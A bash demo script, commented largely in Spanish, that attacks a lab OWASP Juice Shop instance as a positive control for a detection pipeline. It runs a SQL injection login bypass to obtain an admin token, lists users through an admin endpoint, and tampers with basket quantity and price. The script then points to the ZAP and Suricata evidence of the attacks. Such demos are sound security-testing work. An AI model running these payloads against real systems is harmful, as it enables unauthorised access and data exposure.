#!/usr/bin/env bash
# =============================================================================
# Live demo against the Scenario B target (OWASP Juice Shop).
#
# Three visible attacks, none of which modifies the application: the target is
# shown as delivered, because that is the whole point of a positive control.
# This script is NOT part of the evidence chain; the pipeline's evidence is
# produced by Jenkins with its own RUN_ID and is untouched by anything here.
#
#   ./scripts/demo-juice-shop.sh            # uses http://10.20.10.20:3000
#   JUICE_URL=http://127.0.0.1:3000 ./scripts/demo-juice-shop.sh
# =============================================================================
set -uo pipefail

J="${JUICE_URL:-http://10.20.10.20:3000}"
bold() { printf '\n\033[1m%s\033[0m\n' "$*"; }
dim() { printf '\033[2m%s\033[0m\n' "$*"; }
ok() { printf '\033[32m%s\033[0m\n' "$*"; }
warn() { printf '\033[33m%s\033[0m\n' "$*"; }

need() { command -v "$1" >/dev/null || { echo "falta $1" >&2; exit 1; }; }
need curl
need jq

curl -s -m 5 -o /dev/null "$J/" || { echo "Juice Shop no responde en $J" >&2; exit 1; }

bold "0. El objetivo"
dim "$J — OWASP Juice Shop, deliberadamente vulnerable. No se modifica nada."

bold "1. Login sin contraseña (inyección SQL en el formulario)"
LOGIN=$(curl -s -m 5 -X POST "$J/rest/user/login" \
    -H 'Content-Type: application/json' \
    -d '{"email":"'"'"' OR 1=1--","password":"no-importa"}')
TOK=$(printf '%s' "$LOGIN" | jq -r '.authentication.token // empty')
if [ -z "$TOK" ]; then
    warn "el login con SQLi ya no funciona en esta versión; salto al acto 2"
else
    PAYLOAD=$(printf '%s' "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null)
    printf '%s' "$PAYLOAD" | jq -c '{email: .data.email, role: .data.role}'
    ok "token de ${#TOK} caracteres, sin saber la contraseña"
fi

bold "2. Lo que ese token puede hacer: listar usuarios (endpoint de admin)"
if [ -n "${TOK:-}" ]; then
    USERS=$(curl -s -m 5 "$J/api/Users" -H "Authorization: Bearer $TOK")
    COUNT=$(printf '%s' "$USERS" | jq '[.data[]?] | length')
    printf 'usuarios visibles: %s\n' "$COUNT"
    printf '%s' "$USERS" | jq -r '[.data[]? | .email] | .[:5][]' 2>/dev/null | sed 's/^/  - /'
    ok "el rol admin del token abre un endpoint que un usuario normal no ve"
else
    dim "sin token; este acto necesita el anterior"
fi

bold "3. Manipular el carrito: qué acepta y qué no"
PRODUCT=$(curl -s -m 5 "$J/api/Products/1")
PRICE=$(printf '%s' "$PRODUCT" | jq -r '.data.price')
NAME=$(printf '%s' "$PRODUCT" | jq -r '.data.name')
dim "producto 1: $NAME, precio de catálogo $PRICE"
ITEM=$(curl -s -m 5 -X POST "$J/api/BasketItems" \
    -H "Authorization: Bearer ${TOK:-}" -H 'Content-Type: application/json' \
    -d '{"ProductId":1,"quantity":1}')
IID=$(printf '%s' "$ITEM" | jq -r '.data.id // empty')
if [ -z "$IID" ]; then
    warn "no se pudo crear el item; el acto 3 se queda aquí"
else
    ORPHAN=$(printf '%s' "$ITEM" | jq -r 'if ((.data | has("BasketId")) and (.data.BasketId == null)) or ((.data | has("BasketId")) | not) then "sin carrito" else "con carrito" end')
    dim "item $IID creado ($ORPHAN): la API acepta un item que no pertenece a ningún carrito"
    NEG=$(curl -s -m 5 -X PUT "$J/api/BasketItems/$IID" \
        -H "Authorization: Bearer ${TOK:-}" -H 'Content-Type: application/json' \
        -d '{"quantity":-100}')
    QTY=$(printf '%s' "$NEG" | jq -r '.data.quantity // "?"')
    if [ "$QTY" = "-100" ]; then
        ok "la API acepta cantidad -100 (validación de entrada ausente)"
    else
        dim "cantidad negativa rechazada: $QTY"
    fi
    dim "intento de pagar 1 céntimo: se envía price=0.01 en el item"
    PRICE_TRY=$(curl -s -m 5 -X PUT "$J/api/BasketItems/$IID" \
        -H "Authorization: Bearer ${TOK:-}" -H 'Content-Type: application/json' \
        -d '{"quantity":1,"price":0.01}')
    HAS_PRICE=$(printf '%s' "$PRICE_TRY" | jq 'has("data") and (.data | has("price"))')
    if [ "$HAS_PRICE" = "false" ]; then
        ok "el campo price se ignora: el precio vive en el servidor, no en la petición"
        dim "intento enviado: {\"price\":0.01} → respuesta sin campo price"
    else
        warn "la respuesta incluye price: revisa si el servidor lo aceptó"
    fi
fi

bold "4. Dónde está la evidencia de esto en el proyecto"
dim "El ataque no es la prueba: la prueba es que la cadena lo ve."
dim "  · ZAP alert 40018 sobre /rest/user/login  → results/scenario-b/phase2b/<RUN_ID>/zap-sqli.json"
dim "  · Suricata SID 1000001 sobre el PCAP       → results/scenario-b/phase2c/<RUN_ID>/eve.json"
dim "  · correlación 22/22 y gate                 → results/scenario-b/phase2e/<RUN_ID>/"
echo
dim "El script no toca la aplicación ni el pipeline. Los items de carrito que crea"
dim "son datos de laboratorio: se borran al recrear el contenedor juice-shop."
